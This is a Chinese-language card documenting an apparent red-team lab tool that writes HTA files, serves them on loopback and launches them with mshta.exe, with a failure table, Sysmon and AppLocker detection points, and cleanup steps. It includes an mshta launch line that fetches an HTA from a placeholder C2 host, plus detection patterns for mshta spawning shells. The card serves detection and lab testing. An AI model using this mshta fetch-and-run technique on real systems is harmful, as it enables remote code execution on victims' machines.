条件：见卡头前提；`--write` 需要可写目录，覆盖已有文件必须显式 `--force`；`--mark-zone` 必须与 `--write` 同用且仅 Windows NTFS；`--help` 不解析配置也不要求 `mshta.exe`；`--serve --launch --target url --variant fetch` 在默认 `--max-requests 2` 下对应 `GET /<FILE>.hta` 与 `GET /payload.txt` 两次请求，其他变体或 `local` 目标通常只有 1 次或 0 次请求，应按实际请求数设置 `--max-requests`；`CheckError` 退出码只取 0–4，`KeyboardInterrupt` 只在交互终端按 Ctrl+C 时出现，脚本化调用不会触发。
检测/噪声：`--write` 产生 `<HTA_FILE>` 文件创建/写入（Sysmon 11 可观察）；`--mark-zone` 产生 `<HTA_FILE>:Zone.Identifier` 备用数据流写入；`--serve` 产生回环监听与 HTTP 请求日志；`--launch` 产生 `mshta.exe` 进程创建及随后的子进程与网络连接；`main` 自身不产生系统事件，成功路径仅程序自产 JSON Lines 与 `stdout` 输出，失败路径写 `fatal` 日志（含短码与原因，不含配置正文、HTA 正文与凭据）；各动作日志仅记配置摘要、文件字节数、请求行与进程退出状态。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不写文件、不启动进程 | 0 | `E_OK` |
| `--selftest`（默认） | 生成并校验三种模板、校验非法配置、验证转义、篡改拒绝、`Zone.Identifier` 判定、本地/URL 启动命令与 WinError 映射；`stdout` 输出 `self-check ok: variants=3 ... writes=0 network=0` | 0 | `E_OK`（`selftest.begin`/`selfcheck.ok`） |
| `--write --variant run|fetch|vbscript` | 生成并校验 `<HTA_FILE>`，父目录不存在时创建，记字节数；已存在未加 `--force` 时拒绝 | 0 或 1 | `E_OK`（`hta.written`）；覆盖拒绝 `E_ARG` |
| `--write --mark-zone 3`（Windows NTFS） | 写入 `Zone.Identifier`（`ZoneId=3`、本地 `HostUrl`）并记 WARN `zone.prompt_expected`；双击/`--launch` 本地文件预期出现安全提示 | 0 | `E_OK`（`zone.written`/`zone.prompt_expected`） |
| `--serve --variant fetch --max-requests 2` | 绑定 `<LISTEN_HOST>:<LOCAL_PORT>`，提供 `/<FILE>.hta` 与 `/payload.txt`，收满 2 个请求后停止 | 0 | `E_OK`（`server.listen`/`http.request`/`server.stop`） |
| `--serve --launch --target url --variant fetch`（Windows） | 先起回环服务，启动 `mshta.exe "http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta"`；mshta 请求 HTA 后由 `ServerXMLHTTP` 请求 `/payload.txt`，`window.close()` 后退出 | 0 | `E_OK`（`launch.cmd`/`launch.exit`） |
| 本地 HTA 带 `ZoneId` 3/4 且无人值守 | `read_zone_identifier` 识别后记 `zone.prompt_expected`；`mshta.exe` 停在安全提示，超过 `--timeout` 被终止 | 2 | `E_TIMEOUT`（`launch.timeout`） |
| 组策略/SRP/AppLocker 拒绝 `mshta.exe` | `CreateProcess` 返回 WinError 1260；程序记 `launch.blocked` 并停止服务 | 4 | `E_PERM`（`launch.blocked`） |
| `mshta.exe` 不在 PATH | 启动前按 `E_NOT_FOUND` 拒绝，不启动服务外的任何动作（若同时 `--serve` 则 finally 停服务） | 1 | `E_NOT_FOUND` |
| `mshta.exe` 以非 0 退出 | 记 `launch.exit` WARN，按内部失败返回 | 2 | `E_INTERNAL` |
| 回环服务端口被占用或绑定被拒 | 不进入等待，记 `fatal` | 4 | `E_PERM` |
| 回环服务超时未收满请求 | 记 `server.timeout` 后停止服务 | 2 | `E_TIMEOUT` |
| 显式 `--config` 不存在/是目录 | 不继续合并，退出 1 | 1 | `E_ARG` |
| 配置 JSON 语法错误、BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空文件、超 1 MiB | 文件层拒绝 | 3 | `E_JSON` |
| 配置字段类型不符、`CSKF_LOCAL_PORT` 非数字 | 合并层拒绝 | 3 | `E_VERIFY` |
| 主机/URL 非本地、命令含 `<` 或 `</script`、`hta_file` 非 `.hta`、端口越界、枚举非法、覆盖未加 `--force`、`--mark-zone` 未配合 `--write` 或非 Windows、非 Windows `--launch` | 参数或校验失败 | 1 | `E_ARG` |
| 模板被篡改（属性非法、缺调用特征、注入非本地 URL、残留占位符） | 静态校验拒绝，不写盘不启动 | 3 | `E_VERIFY` |

## 对应检测观测

以下观测点按库内 [检测映射](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/检测映射.md) 第 2 节与附录 B、[机制与源码拆解](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/机制与源码拆解.md) 第 3.2–3.3 节整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows 版本与 Sysmon manifest 为准，规则名与阈值**写卡时回填**。

- **进程创建与命令行（首要线索）**：Sysmon 事件 1（ProcessCreate）与 Security 4688（需启用命令行审计）记录 `Image`、`CommandLine`、`ParentImage`、`ParentCommandLine`、`Hashes`。特征：`Image` 以 `\mshta.exe` 结尾且 `CommandLine` 含 `http://`/`https://`、`.hta`、`javascript:`、`vbscript:`、临时目录或下载目录；`ParentImage` 为文档宿主或浏览器（`WINWORD.EXE`、`EXCEL.EXE`、`OUTLOOK.EXE`、`chrome.exe`、`msedge.exe`、`explorer.exe`）而子进程为 `mshta.exe`；`mshta.exe` 随后创建 `powershell.exe`、`cmd.exe`、`wscript.exe`、`cscript.exe`、`mshta.exe` 等子进程（本卡 JScript `shell.Run(..., 0, false)` 与 VBScript `CreateObject("WScript.Shell").Run` 会产生该父子关系；`window.close()` 使父进程先退出，但审计仍保留父映像路径）。误报来源：合法 HTA 管理页、安装程序与内网工具；应记录完整命令行与父进程，不只按进程名封禁。对应 ATT&CK `T1218.005`（System Binary Proxy Execution: Mshta）与 `T1204.002`（User Execution: Malicious File，本地 `.hta` 被用户打开时）。
- **网络连接与 DNS**：URL 启动方式与 `Msxml2.ServerXMLHTTP.6.0` 同步拉取由 `mshta.exe` 自身发起出站连接：Sysmon 事件 3（NetworkConnect）记录 `Image`、`DestinationIp`、`DestinationPort`、`Protocol`，事件 22（DNSEvent）记录解析域名与查询结果；代理/防火墙日志可补足 URL 与响应字节。回环靶场下目标为 `127.0.0.1:<LOCAL_PORT>`，公网或内网异常目的地址、非业务端口与 `mshta.exe` 组合更可疑；`fetch` 变体在进程启动后短时间内出现两次连接/请求（HTA 与其拉取的 URL）。同步 `send()` 期间进程无 UI 交互但保持网络连接，长时间挂起可与默认超时对照。误报：带更新检查或远程帮助的合法 HTA。
- **映像加载与脚本引擎**：Sysmon 事件 7（ImageLoad）记录 `ImageLoaded`、`Signed`、`Hashes`；`mshta.exe` 运行时加载 `mshtml.dll`、`jscript.dll`/`jscript9.dll`、`vbscript.dll`、`urlmon.dll`、`wininet.dll`、`msxml6.dll` 等模块。加载 `msxml6.dll` 与 `mshta.exe` 同时出现、随后出站连接，可佐证 `ServerXMLHTTP` 同步拉取；模块列表本身噪声较大，需与命令行和网络关联。`HTA:APPLICATION` 与 `mshta` 内存特征（进程内存中的 HTA 标记、脚本源码字符串、内联命令与 URL）属于内存扫描线索，依赖扫描器特征，不等同于已执行证明。
- **AMSI 与脚本扫描**：进入受支持脚本宿主的 JScript/VBScript 可产生 AMSI 扫描记录（`AmsiScanBuffer` 调用、Defender 1116/1117 或 EDR 告警），但库内检测映射把 AMSI 对 `mshta` 的覆盖标为预期推理：AMSI 可能不覆盖 `mshta` 全部代码路径、不扫描 HTML 作为下载器本身，且命中不等于执行成功；`--launch` 在启用 AMSI 的环境下应以进程、网络与子进程事件为主证据。
- **文件与备用数据流**：Sysmon 事件 11（FileCreate）观察 `<HTA_FILE>` 写入；`Zone.Identifier` 为 NTFS 备用数据流，普通文件枚举不显示但 `dir /r`、PowerShell `Get-Item -Stream` 或 EDR 文件事件可见；浏览器/邮件客户端写出带 `ZoneId=3` 的 `.hta` 是投递阶段的强线索。本卡 `--write`/`--mark-zone` 在靶场中产生对应文件与流事件，`--write` 仅创建 `.hta` 而不创建 `:Zone.Identifier`，除非显式 `--mark-zone`。
- **AppLocker 与策略拦截**：`Microsoft-Windows-AppLocker/EXE and DLL` 事件 8004（被规则拒绝）与 8002（被规则允许）记录 `RuleName`、`PolicyName`、`FileHash`、`FilePath` 等字段；SRP/AppLocker 拒绝 `mshta.exe` 时 `CreateProcess` 返回 WinError 1260，本卡程序记 `launch.blocked` 与退出码 4。组策略路径、规则 GUID 与事件字段随系统版本变化，**写卡时未在目标机核对**；检测时把事件 8004 的路径/哈希与 Sysmon 1 中缺失的 `mshta.exe` 进程放在同一时间线核对。
- **回环测试服务自身日志**：`server.listen`、`http.request`（`remote_addr`、`bytes`、`msg` 中方法/路径/状态/UA）与 `server.stop` 是**本程序自产** JSON Lines，用于在靶场中确认 `mshta.exe` 确实请求了 `/<FILE>.hta` 与 `/payload.txt`；它们不是 Sysmon 或代理日志，不能替代终端与网络遥测。
- **ATT&CK 回填**：`T1218.005`（System Binary Proxy Execution: Mshta，<https://attack.mitre.org/techniques/T1218.005/>）覆盖 `mshta.exe` 执行本地或远程 HTA；`T1204.002`（User Execution: Malicious File，<https://attack.mitre.org/techniques/T1204.002/>）覆盖用户打开 `.hta` 附件或下载物；库内该卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 删除测试文件：删除 `--write` 生成的 `<HTA_FILE>` 及其父目录（若为空且由本程序创建）；若执行过 `--write --mark-zone`，在 Windows 上删除备用数据流：`Remove-Item -LiteralPath "<HTA_FILE>" -Stream Zone.Identifier`（或直接删除整个 `<HTA_FILE>`，流随文件删除）；核对目录中不残留 `app.hta`、`payload.txt`（程序只在内存提供 `/payload.txt`，不落盘）。
- 清理测试子进程：`--launch` 启动的 `mshta.exe` 在 `window.close()` 后通常自行退出；若 `--timeout` 终止了 `mshta.exe`，检查并结束它启动的测试 `cmd.exe`/`powershell.exe`（按命令行中的 `cskf-lab-marker` 或自编测试命令识别），核对无残留 `mshta.exe` 进程（`Get-Process mshta -ErrorAction SilentlyContinue` 应为空或仅用户自己的合法进程）。
- 删除测试产物与日志：删除 `__pycache__`、`hta_launch_check.pyc`、重定向的 `stderr` 日志（如 `verify.jsonl`）与临时 `cskf.json`；核对仓库中只保留本卡 Markdown，无 `.hta`、二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_APP_NAME`、`CSKF_HTA_FILE`、`CSKF_PAYLOAD_URL`、`CSKF_COMMAND`、`CSKF_C2_HOST`、`CSKF_LISTEN_HOST`、`CSKF_LOCAL_PORT`、`CSKF_VARIANT`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_APP_NAME CSKF_HTA_FILE CSKF_PAYLOAD_URL CSKF_COMMAND CSKF_C2_HOST CSKF_LISTEN_HOST CSKF_LOCAL_PORT CSKF_VARIANT CSKF_LOG_LEVEL`）；若为验证临时启用 Sysmon、AppLocker 审计或脚本块日志，用备份配置恢复并删除采集到的 `.evtx`/`.etl` 副本，复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。
- 回环服务清理：`--serve` 正常退出或 Ctrl+C 时由 `finally` 调用 `stop_lab_server` 关闭监听；若进程被强制结束，核对 `<LOCAL_PORT>` 无残留监听（`netstat -ano | findstr :<LOCAL_PORT>` 为空），必要时结束异常残留的 Python 测试进程。
- 若在隔离虚拟机内写入过 `Zone.Identifier` 或临时修改过 AppLocker/SRP 测试策略，恢复虚拟机快照或按策略导出文件还原，并复验 `mshta.exe` 在测试前策略下可/不可启动的基线一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-175 需求行与交付约定；本次按限制只写卡文件，未改 README 与交接表）。
- [机制与源码拆解：投递格式与恶意附件](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/机制与源码拆解.md) 第 3.2–3.3 节（HTA 运行模型、T1218.005 描述、检测盲区）、[检测映射：投递格式与恶意附件](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/投递格式与恶意附件/检测映射.md) 第 2 节与附录 B（Sysmon/ETW/AMSI 观测点、`mshta.exe` 规则方向与 `FIXTURE_HTA_BENIGN` 验证思路）；均为静态阅读与文档核对，未执行其中样本。
- [数据契约](../../../../../项目文档/数据契约.md) 与公共约定中的 127.0.0.1、`./cskf.json`、`./cskf.jsonl`、退出码表与脱敏规则；本卡所有回环地址、端口、时间戳与字节数为示意值。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| HTML Applications（ms536496） | Microsoft Learn（Internet Explorer 文档存档） | <https://learn.microsoft.com/en-us/previous-versions/ms536496(v=vs.85)> | 在线页；库内未复制正文，仅核对 URL | 页面文档许可需按其站点条款；仅作出处登记 |
| WScript.Shell object / Run method | Microsoft Learn（Windows Script Host 文档） | 入口 <https://learn.microsoft.com/en-us/windows/win32/>；具体 `WScript.Shell` 与 `Run` 方法页 URL 写卡时未联网核对，待核实 | 在线页；`Run(strCommand, [intWindowStyle], [bWaitOnReturn])` 中窗口样式 `0` 为隐藏、第三参数为等待标志 | 文档 CC BY 4.0（按微软文档站点条款） |
| ServerXMLHTTP object / setTimeouts method | Microsoft Learn（MSXML 6.0 SDK 文档） | 写卡时未联网核对具体页面 URL，待核实（检索 `ServerXMLHTTP object`、`setTimeouts method`） | 在线页；同步 `open(..., false)`、`send` 与 resolve/connect/send/receive 四段超时参数 | 文档 CC BY 4.0（按微软文档站点条款） |
| Zone.Identifier 与 Attachment Manager（Mark of the Web） | Microsoft Learn（安全与 IE 平台文档） | 写卡时未联网核对具体页面 URL，待核实（检索 `Zone.Identifier`、`Attachment Manager`、`Mark of the Web`） | 在线页；`[ZoneTransfer]` 段与 `ZoneId` 3/4 的 Internet/受限站点含义 | 文档 CC BY 4.0（按微软文档站点条款） |
| AppLocker 策略与事件 8002/8004 | Microsoft Learn（Windows 安全文档） | <https://learn.microsoft.com/en-us/windows/security/application-control/app-control-for-business/applocker/applocker-policies> | 在线页；事件字段与规则名以目标系统版本为准 | 文档 CC BY 4.0（按微软文档站点条款） |
| MITRE ATT&CK：T1218.005 Mshta；T1204.002 Malicious File | The MITRE Corporation | <https://attack.mitre.org/techniques/T1218.005/> ；<https://attack.mitre.org/techniques/T1204.002/> | 页面版本以官方站点为准；库内 STIX 派生对象见投递格式专题 `上游原文/attack-stix-data/derived/attack-patterns-selected.json` | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Windows 10/11 与 Python 版本说明 | Microsoft；Python Software Foundation | <https://www.microsoft.com/windows> ；<https://www.python.org/downloads/> | Windows 10/11 x64 自带 `mshta.exe`（已标记弃用）；Python 3.11+（按 D02 第 8 节基线） | 官方文档与工具许可见对应页面 |

### 许可

本文与所附 Python 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、COM 对象名、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；未复制上游文档正文、未并入第三方源码。文中不包含真实 C2 地址、公网 IP、令牌、凭据、密钥与真实恶意代码，示例文件、命令、时间戳与字节数均为自编或虚构。
取得日期：2026-12-23。

